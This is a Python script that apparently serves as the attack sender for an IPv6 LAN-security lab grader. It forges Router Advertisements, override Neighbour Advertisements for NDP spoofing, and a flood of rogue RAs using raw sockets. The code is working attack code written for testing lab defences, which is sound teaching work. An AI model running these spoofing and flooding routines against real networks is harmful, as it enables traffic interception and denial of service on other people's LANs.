#!/usr/bin/env python3
# ipv6_attack_probe
# -------------------------------------------------
# Stand-alone IPv6 attack sender run inside a lab machine by the grader of the IPv6 LAN-security
# lab (lab/sre/_DRAFT_misc/lan-attacks3.py; see the command builders / parsers in lib/ipv6_lan.py).
# Standard library only (AF_PACKET raw sockets), so the grader never depends on scapy or thc-ipv6
# (those are for the student to see the attack with the real tools).
#
# It is a *controlled* sender: every frame it forges depends on lab data only, so the command is
# identical on every grade pass.  It never commits any state on a victim beyond the forged
# advertisements, and the grader reads the victim afterwards (its routes / its neighbour cache) to
# decide whether the defence held.  It builds frames from scratch (the reading of RAs / DHCPv6 is
# in lib/ipv6_probe.py, left untouched for the other IPv6 labs).
#
# usage: ipv6_attack_probe.py <urlsafe-base64 of a JSON spec>
#
#   fake_ra  — send a forged Router Advertisement (ICMPv6 type 134) from `router_ll` announcing
#              itself as a router (router_lifetime) and the prefix `prefix`/`prefix_len` (SLAAC):
#       {"mode": "fake_ra", "iface": "eth0", "router_ll": "fe80::bad", "src_mac": "02:..",
#        "prefix": "2001:db8:bad::", "prefix_len": 64, "lifetime": 1800, "dst": "ff02::1",
#        "count": 3, "interval": 0.2}
#
#   fake_na  — send a forged Neighbour Advertisement (ICMPv6 type 136, override) claiming `target`
#              is at `target_mac`, to the victim `dst_ip` / `dst_mac` (NDP spoofing):
#       {"mode": "fake_na", "iface": "eth0", "target": "2001:db8::1", "target_mac": "02:..",
#        "src_ip": "fe80::bad", "dst_ip": "2001:db8::2", "dst_mac": "aa:..", "count": 3}
#
#   ra_flood — send `count` forged RAs, each a distinct prefix / source (the neighbour-table flood
#              that flood_router26 does): report how many were sent.
#       {"mode": "ra_flood", "iface": "eth0", "base_prefix": "2001:db8:f", "prefix_len": 64,
#        "count": 40, "interval": 0.02}
#
# Always prints one JSON document on stdout and exits 0:
#   {"errors": [...], "result": {...}}
import base64
import ipaddress
import json
import socket
import struct
import sys
import time

ETH_P_IPV6 = 0x86DD
NEXT_HEADER_ICMPV6 = 58
ND_ROUTER_ADVERT = 134
ND_NEIGHBOR_ADVERT = 136
OPT_SOURCE_LINKADDR = 1
OPT_TARGET_LINKADDR = 2
OPT_PREFIX_INFO = 3
ALL_NODES = "ff02::1"
DEFAULT_COUNT = 3
DEFAULT_INTERVAL = 0.2
NA_FLAG_OVERRIDE = 0x20000000             # O bit (R=0: not a router, S=0: unsolicited)


def _mac_bytes(mac):
    return bytes(int(x, 16) for x in str(mac).replace('-', ':').split(':'))


def _multicast_mac(addr6):
    """The Ethernet multicast MAC of an IPv6 multicast address (33:33 + its last four bytes)."""
    packed = ipaddress.IPv6Address(addr6).packed
    return b'\x33\x33' + packed[12:16]


def _icmp6_checksum(src, dst, payload):
    """The ICMPv6 checksum over the IPv6 pseudo-header and *payload*."""
    pseudo = (ipaddress.IPv6Address(src).packed + ipaddress.IPv6Address(dst).packed
              + struct.pack('!I', len(payload)) + b'\x00\x00\x00' + struct.pack('!B', NEXT_HEADER_ICMPV6))
    data = pseudo + payload
    if len(data) % 2:
        data += b'\x00'
    total = sum(struct.unpack(f'!{len(data) // 2}H', data))
    total = (total >> 16) + (total & 0xffff)
    total += total >> 16
    return (~total) & 0xffff


def _ipv6_frame(src_mac, dst_mac, src, dst, payload):
    """An Ethernet frame carrying the ICMPv6 *payload* (checksum filled in) from *src* to *dst*."""
    payload = payload[:2] + struct.pack('!H', _icmp6_checksum(src, dst, payload)) + payload[4:]
    ipv6 = struct.pack('!IHBB', (6 << 28), len(payload), NEXT_HEADER_ICMPV6, 255)
    ipv6 += ipaddress.IPv6Address(src).packed + ipaddress.IPv6Address(dst).packed
    frame = dst_mac + src_mac + struct.pack('!H', ETH_P_IPV6) + ipv6 + payload
    if len(frame) < 60:
        frame += b'\x00' * (60 - len(frame))
    return frame


def _prefix_option(prefix, prefix_len, valid, preferred, autonomous=True, on_link=True):
    flags = (0x80 if on_link else 0) | (0x40 if autonomous else 0)
    net = ipaddress.IPv6Network(f"{prefix}/{prefix_len}", strict=False)
    return struct.pack('!BBBBII', OPT_PREFIX_INFO, 4, prefix_len, flags, valid, preferred) \
        + b'\x00\x00\x00\x00' + net.network_address.packed


def _linkaddr_option(opt_type, mac):
    return struct.pack('!BB', opt_type, 1) + _mac_bytes(mac)


def _router_advert(src_mac, prefix, prefix_len, lifetime):
    # the field layout: type(1) code(1) cksum(2) cur_hop(1) flags(1) router_lifetime(2) reachable(4) retrans(4)
    body = struct.pack('!BBHBBHII', ND_ROUTER_ADVERT, 0, 0, 64, 0, lifetime, 0, 0)
    body += _linkaddr_option(OPT_SOURCE_LINKADDR, src_mac)
    body += _prefix_option(prefix, prefix_len, lifetime, lifetime)
    return body


def _neighbor_advert(target, target_mac):
    body = struct.pack('!BBHI', ND_NEIGHBOR_ADVERT, 0, 0, NA_FLAG_OVERRIDE)
    body += ipaddress.IPv6Address(target).packed
    body += _linkaddr_option(OPT_TARGET_LINKADDR, target_mac)
    return body


def _open(iface):
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_IPV6))
    sock.bind((iface, ETH_P_IPV6))
    return sock


def do_fake_ra(spec, errors):
    sock = _open(spec['iface'])
    try:
        src_mac = _mac_bytes(spec['src_mac'])
        dst = spec.get('dst', ALL_NODES)
        dst_mac = _mac_bytes(spec['dst_mac']) if spec.get('dst_mac') else _multicast_mac(dst)
        body = _router_advert(spec['src_mac'], spec['prefix'], int(spec.get('prefix_len', 64)),
                              int(spec.get('lifetime', 1800)))
        frame = _ipv6_frame(src_mac, dst_mac, spec['router_ll'], dst, body)
        count, interval = int(spec.get('count', DEFAULT_COUNT)), float(spec.get('interval', DEFAULT_INTERVAL))
        for n in range(count):
            sock.send(frame)
            if n + 1 < count:
                time.sleep(interval)
        return {'sent': count, 'prefix': spec['prefix'], 'router_ll': spec['router_ll']}
    finally:
        sock.close()


def do_fake_na(spec, errors):
    sock = _open(spec['iface'])
    try:
        src_mac = _mac_bytes(spec['target_mac'])
        dst_mac = _mac_bytes(spec['dst_mac'])
        body = _neighbor_advert(spec['target'], spec['target_mac'])
        frame = _ipv6_frame(src_mac, dst_mac, spec.get('src_ip', spec['target']), spec['dst_ip'], body)
        count, interval = int(spec.get('count', DEFAULT_COUNT)), float(spec.get('interval', DEFAULT_INTERVAL))
        for n in range(count):
            sock.send(frame)
            if n + 1 < count:
                time.sleep(interval)
        return {'sent': count, 'target': spec['target'], 'target_mac': spec['target_mac']}
    finally:
        sock.close()


def do_ra_flood(spec, errors):
    sock = _open(spec['iface'])
    try:
        base = spec['base_prefix'].rstrip(':')
        prefix_len = int(spec.get('prefix_len', 64))
        count, interval = int(spec.get('count', 40)), float(spec.get('interval', 0.02))
        sent = 0
        for n in range(count):
            mac = f"02:00:de:ad:{(n >> 8) & 0xff:02x}:{n & 0xff:02x}"
            router_ll = f"fe80::de:ad:{n:x}"
            prefix = f"{base}:{n:x}::"
            body = _router_advert(mac, prefix, prefix_len, 1800)
            frame = _ipv6_frame(_mac_bytes(mac), _multicast_mac(ALL_NODES), router_ll, ALL_NODES, body)
            sock.send(frame)
            sent += 1
            if interval:
                time.sleep(interval)
        return {'sent': sent}
    finally:
        sock.close()


MODES = {'fake_ra': do_fake_ra, 'fake_na': do_fake_na, 'ra_flood': do_ra_flood}


def main(argv):
    errors, result = [], {}
    try:
        spec = json.loads(base64.urlsafe_b64decode(argv[1]))
        handler = MODES.get(spec.get('mode'))
        if handler is None:
            errors.append(f"unknown mode {spec.get('mode')!r}")
        else:
            result = handler(spec, errors)
    except Exception as e:
        errors.append(f"{type(e).__name__}: {e}")
    print(json.dumps({'errors': errors, 'result': result}, sort_keys=True))
    return 0


if __name__ == '__main__':
    sys.exit(main(sys.argv))
